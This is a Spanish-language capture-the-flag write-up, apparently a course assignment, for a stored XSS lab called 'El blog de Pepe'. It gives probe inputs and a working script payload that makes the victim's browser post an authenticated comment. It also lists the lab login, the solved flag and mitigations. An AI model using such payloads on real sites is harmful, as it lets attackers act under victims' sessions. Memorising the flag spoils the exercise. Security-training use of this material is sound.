![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-2%20Lab%20El%20blog%20de%20Pepe-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-Stored%20XSS-critical)

# 📝 Objetivo 2 — Laboratorio "El blog de Pepe" (Stored XSS)

> ℹ️ **Nota:** Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 🧠 Enunciado

> Pepe (un político) tiene un blog secreto donde ciertas personas dejan comentarios. **Si él responde algo en el blog, cumple su promesa.** Hay que lograr que Pepe responda *"Voy a derogar la ley 1542-A"*.
> - Acceso al blog: usuario `teny` / clave `Teny1805` (podemos dejar comentarios).
> - Hay un disparador de **ingeniería social**: ingresando el dominio del desafío, se obliga a **Pepe** a entrar al blog (una vez por minuto).

---

## 🔍 Análisis

La app es **PHP + MySQL** (se filtró en un error inicial: `comun.php`, `index.php`, host DB `chl-blog-pepe-…`, user `root`, db `pepe`).

El flujo: logueado como `teny`, hay un formulario **Petición** (`POST comentarios.php`, campo `txtComentario`) y abajo se listan los **"Comentarios realizados"**. 

**Probe de contexto de salida** — envié `teny-probe-123 <b>NEGRITA</b> fin`:

➡️ Se renderizó la palabra **en negrita** → el comentario se **inyecta como HTML crudo**, sin escapar (sin `htmlspecialchars`). **Stored XSS confirmado**.

**Confirmación de ejecución de script** — guardé `<script>document.title='XSSPROBE'</script>`; al recargar, el título cambió a `XSSPROBE` → los `<script>` almacenados **se ejecutan al cargar la página** (render server-side, **sin CSP**).

Como **Pepe** también visita `comentarios.php` (vía el disparador de ingeniería social), **mi `<script>` almacenado se ejecuta en el navegador de Pepe**, con su sesión.

---

## 💥 Explotación

El impacto de XSS que importa acá no es un `alert`, sino **ejecutar una acción autenticada como la víctima**: que el navegador de Pepe **publique un comentario como Pepe** con el texto pedido.

Payload guardado como comentario (con un *guard* para que dispare **solo cuando lo ve Pepe**, usando el `<span id="nombre_usuario">` del header):

```html
<script>
if ((document.getElementById('nombre_usuario')||{}).textContent == 'pepe') {
  fetch('comentarios.php', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'txtComentario=' + encodeURIComponent('Voy a derogar la ley 1542-A') + '&btnEnviar=Enviar'
  });
}
</script>
```

Luego, en el enunciado, ingresé el **dominio de la instancia** en el campo *"Engañar a Pepe para que ingrese al Blog"* → *"Pepe está por acceder al blog"*.

> El *guard* evita que el payload dispare en mi propio navegador (teny). Además es necesario distinguir: el reto **exige que el autor del comentario sea `pepe`**, no `teny` (si bastara con que `teny` lo escribiera, el reto sería trivial sin XSS).

Al recargar `comentarios.php`:

```
Comentarios realizados
GANASTE: c4c309a13c8fc4c5f48e72e4154dc812
...
Usuario: pepe
Voy a derogar la ley 1542-A
```

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **Stored XSS** en el comentario (`txtComentario`) renderizado sin escapar |
| Técnica | Payload `<script>` que, al verlo Pepe, hace un **POST autenticado como Pepe** publicando la respuesta |
| Disparo | Ingeniería social del enunciado (fuerza la visita de Pepe) |
| **Flag** | `c4c309a13c8fc4c5f48e72e4154dc812` |

Juez: **válido** → laboratorio **Resuelto** (~35% lo resolvió). ✅

---

## 🛡️ Mitigación

- **Codificar la salida** del comentario según el contexto (`htmlspecialchars($txt, ENT_QUOTES, 'UTF-8')` al imprimir en HTML) → el payload se mostraría como texto, no se ejecutaría.
- **Sanitización con lista blanca** (p. ej. HTMLPurifier) si se quisiera permitir formato básico.
- **CSP** (`default-src 'self'; script-src 'self'`) como defensa en profundidad: bloquea `<script>` inline aunque se cuele.
- Cookies `HttpOnly`/`Secure`/`SameSite` (reduce impacto, no cura el XSS).
- Tokens **anti-CSRF** en el form de comentarios: no evitan el XSS mismo-origen, pero suben la barrera para abusos.
